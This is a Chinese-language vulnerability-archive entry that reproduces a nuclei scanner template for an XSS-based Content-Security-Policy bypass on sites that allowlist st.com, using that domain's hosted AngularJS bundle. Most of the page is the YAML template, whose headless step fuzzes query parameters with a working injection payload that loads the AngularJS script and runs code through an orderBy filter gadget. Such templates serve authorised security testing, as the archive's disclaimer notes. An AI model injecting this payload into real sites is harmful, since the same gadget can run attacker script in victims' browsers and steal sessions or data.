---
title: 'st-angular-csp-bypass: Content-Security-Policy Bypass - ST Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: st-angular
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/st-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/yPqJ-KqJufqyHPMVP5yUsvy1BWxAS_dxHEpUlY_mHYj8bjUP-NY6fYxVS2AhDuDJ-4QETuPX1eYA-U1ooGICQVKoU_WYHRBcPCIzJqLyoizq8wc
references:
- https://s4e.io/tools/st-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
---

# st-angular-csp-bypass: Content-Security-Policy Bypass - ST Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yPqJ-KqJufqyHPMVP5yUsvy1BWxAS_dxHEpUlY_mHYj8bjUP-NY6fYxVS2AhDuDJ-4QETuPX1eYA-U1ooGICQVKoU_WYHRBcPCIzJqLyoizq8wc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：st-angular
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: st-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - ST Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,st-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "st.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: st_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://www.st.com/etc/clientlibs/st-search-cx/stangularjs.min.d9f5c8180af41b5cae710870b6b018fe.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "st_angular_csp_xss == true"
# digest: 4a0a004730450221008849d9057feb93c9a251af87abdf80e4de2e9836e51ba09fc7a3ff75c548e5b3022042dc820abe8a0106b886de05c3248abfdb5dde67d3d502b23c0ba500aca53906:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_st-angular-csp-bypass-content-security-policy-bypass-st-angular.yaml`](../../pocs/2025/2025_st-angular-csp-bypass-content-security-policy-bypass-st-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/st-angular-csp-bypass.yaml
- https://s4e.io/tools/st-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
